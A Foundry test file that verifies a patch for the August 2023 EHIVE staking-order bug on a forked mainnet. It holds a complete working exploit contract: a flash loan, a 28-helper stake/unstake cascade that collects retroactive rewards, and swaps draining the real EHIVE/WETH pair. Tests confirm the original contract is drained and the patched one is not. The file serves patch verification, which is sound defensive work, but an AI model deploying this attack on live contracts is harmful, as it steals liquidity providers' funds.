// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the EHIVE (Aug 2023) stake-ordering bug.
//
// The fix (patch/fix.diff): stake() adds _userEarned() to `earned` BEFORE it adds
// stakeAmount to `staked` (the two statements are swapped). The reward for the elapsed
// period is then computed on the principal that was actually staked during it.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/EHIVE.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-08-EHIVE_exp --match-path test/EHIVE_patch.sol -vv

interface IEHIVEPatch is IERC20 {
    function stake(uint256 stakeAmount, uint256 validator) external;
    function unstake(uint256 validator) external;
    function userStaked(address staker, uint256 validator) external view returns (uint256);
    function userEarned(address staker, uint256 validator) external view returns (uint256);
    function apr() external view returns (uint256);
}

IERC20 constant WETH_ = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IEHIVEPatch constant EHIVE_ = IEHIVEPatch(0x4Ae2Cd1F5B8806a973953B76f9Ce6d5FAB9cdcfd);
IAaveFlashloan constant AAVE_ = IAaveFlashloan(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
IUniswapV2Pair constant PAIR_ = IUniswapV2Pair(0xAE851769593AC6048D36BC123700649827659A82);

/// The DeFiHackLabs helper (UnstakeContract in test/EHIVE_exp.sol), unchanged.
contract EHIVEPatchHelper {
    function stake(uint256 amount) external {
        EHIVE_.stake(amount, 0);
    }

    function unstake(address _user) external {
        EHIVE_.stake(EHIVE_.balanceOf(address(this)), 0);
        EHIVE_.unstake(0);
        EHIVE_.transfer(_user, EHIVE_.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/EHIVE_exp.sol, moved into its own contract so it
/// can run against both versions.
contract EHIVEPatchAttacker {
    address[28] public contractList;

    function prepare() external {
        for (uint256 i; i < contractList.length; ++i) {
            address deployedContract = address(new EHIVEPatchHelper());
            EHIVEPatchHelper(deployedContract).stake(0);
            contractList[i] = deployedContract;
        }
    }

    function run() external {
        WETH_.approve(address(AAVE_), type(uint256).max);
        AAVE_.flashLoanSimple(address(this), address(WETH_), 18e18, new bytes(1), 0);
    }

    function executeOperation(address, uint256, uint256, address, bytes calldata) external returns (bool) {
        WETHToEHIVE();
        EHIVE_.transfer(contractList[0], EHIVE_.balanceOf(address(this)));
        for (uint256 i; i < 27; ++i) {
            EHIVEPatchHelper(contractList[i]).unstake(contractList[i + 1]);
        }
        EHIVEPatchHelper(contractList[27]).unstake(address(this));
        EHIVEToWETH();
        return true;
    }

    function WETHToEHIVE() internal {
        (uint112 reserveEHIVE, uint112 reserveWETH,) = PAIR_.getReserves();
        uint256 amount0Out = calcAmount(reserveEHIVE, reserveWETH, WETH_.balanceOf(address(this)));
        WETH_.transfer(address(PAIR_), WETH_.balanceOf(address(this)));
        PAIR_.swap(amount0Out, 0, address(this), bytes(""));
    }

    function EHIVEToWETH() internal {
        (uint112 reserveEHIVE, uint112 reserveWETH,) = PAIR_.getReserves();
        EHIVE_.transfer(address(PAIR_), EHIVE_.balanceOf(address(this)));
        uint256 amount1Out = calcAmount(reserveWETH, reserveEHIVE, EHIVE_.balanceOf(address(PAIR_)) - reserveEHIVE);
        PAIR_.swap(0, amount1Out - 100, address(this), bytes(""));
    }

    function calcAmount(uint256 reserve1, uint256 reserve2, uint256 balance) internal pure returns (uint256) {
        uint256 a = (balance * 997);
        uint256 b = a * reserve1;
        uint256 c = (reserve2 * 1000) + a;
        return b / c;
    }
}

contract EHIVEPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x4ae2cd1f5b8806a973953b76f9ce6d5fab9cdcfd.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_690_497);
        vm.label(address(WETH_), "WETH");
        vm.label(address(EHIVE_), "EHIVE");
        vm.label(address(AAVE_), "AaveFlashloan");
        vm.label(address(PAIR_), "EHIVE_WETH");
    }

    function _applyPatch() internal {
        vm.etch(address(EHIVE_), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same preparation as the PoC: 28 helpers stake(0), then 38 days pass.
    function _prepare() internal returns (EHIVEPatchAttacker attacker) {
        // CREATE2: the fork state already has code at this test's CREATE addresses.
        attacker = new EHIVEPatchAttacker{salt: keccak256("EHIVE patch attacker")}();
        attacker.prepare();
        vm.warp(block.timestamp + 38 days);
    }

    /// Control: on the original code the same attack nets ~9.33 WETH out of the pair.
    function test_vulnerable_cascadeDrainsPool() public {
        EHIVEPatchAttacker attacker = _prepare();
        uint256 pairWethBefore = WETH_.balanceOf(address(PAIR_));
        uint256 supplyBefore = EHIVE_.totalSupply();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", WETH_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair WETH lost", pairWethBefore - WETH_.balanceOf(address(PAIR_)), 18);
        emit log_named_decimal_uint("vulnerable: EHIVE minted", EHIVE_.totalSupply() - supplyBefore, 18);
        assertGt(WETH_.balanceOf(address(attacker)), 9 ether, "vulnerable EHIVE should be exploited");
    }

    /// The patched contract: the cascade mints nothing, so the flash loan cannot be repaid
    /// and the whole attack reverts. The pair keeps its WETH and no EHIVE is minted.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        EHIVEPatchAttacker attacker = _prepare();
        uint256 pairWethBefore = WETH_.balanceOf(address(PAIR_));
        uint256 supplyBefore = EHIVE_.totalSupply();

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", WETH_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WETH", WETH_.balanceOf(address(PAIR_)), 18);
        assertEq(WETH_.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(WETH_.balanceOf(address(PAIR_)), pairWethBefore, "pair keeps its WETH");
        assertEq(EHIVE_.totalSupply(), supplyBefore, "no EHIVE reward minted");
    }

    /// Shows why the attack reverts: one helper hop on the patched code returns exactly
    /// the principal, while the original code pays ~5.2% retroactive reward on it.
    function test_patched_restakeIntoOldSlotEarnsNothing() public {
        _applyPatch();
        EHIVEPatchHelper helper = new EHIVEPatchHelper{salt: keccak256("EHIVE patch helper")}();
        helper.stake(0);
        vm.warp(block.timestamp + 38 days);

        uint256 amount = 1_000_000_000e18;
        deal(address(EHIVE_), address(helper), amount);
        helper.unstake(address(this));
        emit log_named_decimal_uint("patched: one hop returns", EHIVE_.balanceOf(address(this)), 18);
        assertEq(EHIVE_.balanceOf(address(this)), amount, "no retroactive reward on new principal");
    }

    /// Honest staking still works: the reward accrued on the first deposit is kept when
    /// the user adds more, and the added principal earns only from the moment it is staked.
    function test_patched_honestStakerKeepsAccruedReward() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 first = 1_000_000e18;
        uint256 second = 3_000_000e18;
        deal(address(EHIVE_), alice, first + second);
        uint256 apr = EHIVE_.apr();

        vm.startPrank(alice);
        EHIVE_.stake(first, 0);
        vm.warp(block.timestamp + 30 days);
        EHIVE_.stake(second, 0);
        vm.warp(block.timestamp + 10 days);

        uint256 rate1 = first * apr / 100 / 365 / 24 / 60 / 60;
        uint256 rate2 = (first + second) * apr / 100 / 365 / 24 / 60 / 60;
        uint256 expected = rate1 * 30 days + rate2 * 10 days;
        assertEq(EHIVE_.userStaked(alice, 0), first + second, "principal recorded");
        assertEq(EHIVE_.userEarned(alice, 0), expected, "reward = first for 40 days + second for 10 days");

        EHIVE_.unstake(0);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice reward", EHIVE_.balanceOf(alice) - first - second, 18);
        assertEq(EHIVE_.balanceOf(alice), first + second + expected, "principal plus earned reward paid out");
    }
}
